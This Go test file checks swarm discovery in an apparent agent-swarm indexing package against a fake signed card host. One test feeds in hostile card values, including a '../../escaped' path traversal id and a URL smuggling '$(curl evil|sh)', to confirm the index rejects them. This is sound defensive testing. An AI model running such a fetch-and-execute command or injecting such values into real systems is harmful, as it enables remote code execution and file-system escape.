package index

import (
	"context"
	"crypto/ed25519"
	"encoding/json"
	"io"
	"log"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/earakely-scale/OpenAgentSwarm/internal/proto"
	"github.com/earakely-scale/OpenAgentSwarm/internal/state"
)

// fakeHost serves an AI Catalog and one Agent Card per swarm, with whatever parameters a test gives it, signed with
// its key and carrying a genesis of its own for each handle.
type fakeHost struct {
	mu      sync.Mutex
	srv     *httptest.Server
	key     ed25519.PrivateKey
	cards   map[string]map[string]any
	genesis map[string]json.RawMessage
	ids     map[string]string
	down    bool
}

func newFakeHost(t *testing.T) *fakeHost {
	f := &fakeHost{key: proto.NewKey(), cards: map[string]map[string]any{}, genesis: map[string]json.RawMessage{},
		ids: map[string]string{}}
	f.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		defer f.mu.Unlock()
		if f.down {
			http.Error(w, "down", http.StatusInternalServerError)
			return
		}
		if r.URL.Path == "/.well-known/ai-catalog.json" {
			entries := []map[string]any{}
			for h := range f.cards {
				entries = append(entries, map[string]any{"type": "application/a2a-agent-card+json",
					"url": f.srv.URL + "/s/" + h + "/.well-known/agent-card.json"})
			}
			json.NewEncoder(w).Encode(map[string]any{"specVersion": "0.9", "entries": entries})
			return
		}
		h := strings.TrimSuffix(strings.TrimPrefix(r.URL.Path, "/s/"), "/.well-known/agent-card.json")
		if p, ok := f.cards[h]; ok {
			params := map[string]any{"host_key": proto.DIDKey(f.key.Public().(ed25519.PublicKey)),
				"genesis": f.genesis[h]}
			for k, v := range p {
				params[k] = v
			}
			card := map[string]any{"name": h, "capabilities": map[string]any{
				"extensions": []map[string]any{{"uri": proto.ExtURI, "params": params}}}}
			if err := proto.SignCard(card, f.key); err != nil {
				t.Error(err)
			}
			json.NewEncoder(w).Encode(card)
			return
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(f.srv.Close)
	return f
}

func (f *fakeHost) set(handle string, p map[string]any) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if p == nil {
		delete(f.cards, handle)
	} else {
		f.cards[handle] = p
	}
}

// swarm is the id of the handle's swarm on this host, from a genesis naming the host's key.
func (f *fakeHost) swarm(t *testing.T, handle string) string {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.genesis[handle] == nil {
		g := state.Genesis{Kind: "swarm.genesis", Name: handle, Goal: "Be found", Join: state.Join{Mode: "open"},
			HostKey: proto.DIDKey(f.key.Public().(ed25519.PublicKey))}
		m, _ := proto.NewMessage("", g, "")
		if err := proto.Sign(&m, proto.Meta{Author: "founder", N: 1}, proto.NewKey()); err != nil {
			t.Fatal(err)
		}
		id, canonical, _ := proto.ID(m)
		f.genesis[handle], f.ids[handle] = canonical, proto.SwarmIDFromGenesis(id)
	}
	return f.ids[handle]
}

func (f *fakeHost) password(t *testing.T, handle string) map[string]any {
	return map[string]any{"swarm": f.swarm(t, handle), "url": f.srv.URL + "/s/" + handle, "join_mode": "password",
		"members": 3}
}

func quiet(x *Index) *Index {
	x.Log = log.New(io.Discard, "", 0)
	return x
}

func handles(x *Index) string {
	var out []string
	for _, s := range x.Swarms() {
		out = append(out, s.Handle)
	}
	return strings.Join(out, ",")
}

func TestDiscoverDelistsPerHost(t *testing.T) {
	a, b := newFakeHost(t), newFakeHost(t)
	a.set("alpha", a.password(t, "alpha"))
	b.set("beta", b.password(t, "beta"))
	x := quiet(New(t.TempDir(), func() ([]string, error) { return []string{a.srv.URL, b.srv.URL}, nil }))
	ctx := context.Background()
	x.Discover(ctx)
	if got := handles(x); got != "alpha,beta" && got != "beta,alpha" {
		t.Fatalf("directory: %q", got)
	}
	b.down = true
	a.set("alpha", nil)
	x.Discover(ctx)
	if got := handles(x); got != "beta" {
		t.Fatalf("alpha left its host's catalog and beta's host is down; directory: %q", got)
	}
	b.down = false
	b.set("beta", nil)
	x.Discover(ctx)
	if got := handles(x); got != "" {
		t.Fatalf("directory: %q", got)
	}
}

func TestDiscoverRefusesWhatAHostCantList(t *testing.T) {
	root := t.TempDir()
	a, b := newFakeHost(t), newFakeHost(t)
	a.set("alpha", a.password(t, "alpha"))
	b.swarm(t, "ghost")
	b.set("ghost", map[string]any{"url": b.srv.URL + "/s/ghost", "join_mode": "password"})
	b.swarm(t, "evil")
	b.set("evil", map[string]any{"swarm": "../../escaped", "url": b.srv.URL + "/s/evil", "join_mode": "open"})
	b.set("shadow", map[string]any{"swarm": b.swarm(t, "shadow"), "url": a.srv.URL + "/s/alpha",
		"join_mode": "password"})
	b.set("shell", map[string]any{"swarm": b.swarm(t, "shell"), "url": b.srv.URL + "/s/x$(curl evil|sh)",
		"join_mode": "open"})
	x := quiet(New(filepath.Join(root, "x", "index"), func() ([]string, error) { return []string{a.srv.URL, b.srv.URL}, nil }))
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	x.Discover(ctx)
	if got := handles(x); got != "alpha" {
		t.Fatalf("only alpha is a host's own, well-formed swarm; directory: %q", got)
	}
	if _, err := os.Stat(filepath.Join(root, "escaped")); err == nil {
		t.Fatal("a swarm id from a card was used as a path outside the index's folder")
	}
	if _, ok := x.Detail(x.lookup("no.such.host", "nothing")); ok {
		t.Fatal("a lookup of an unknown swarm found one")
	}
	if s := x.Stats(); s.Swarms != 1 || s.Agents != 0 {
		t.Fatalf("a password swarm's claimed members count as checked agents: %+v", s)
	}
}
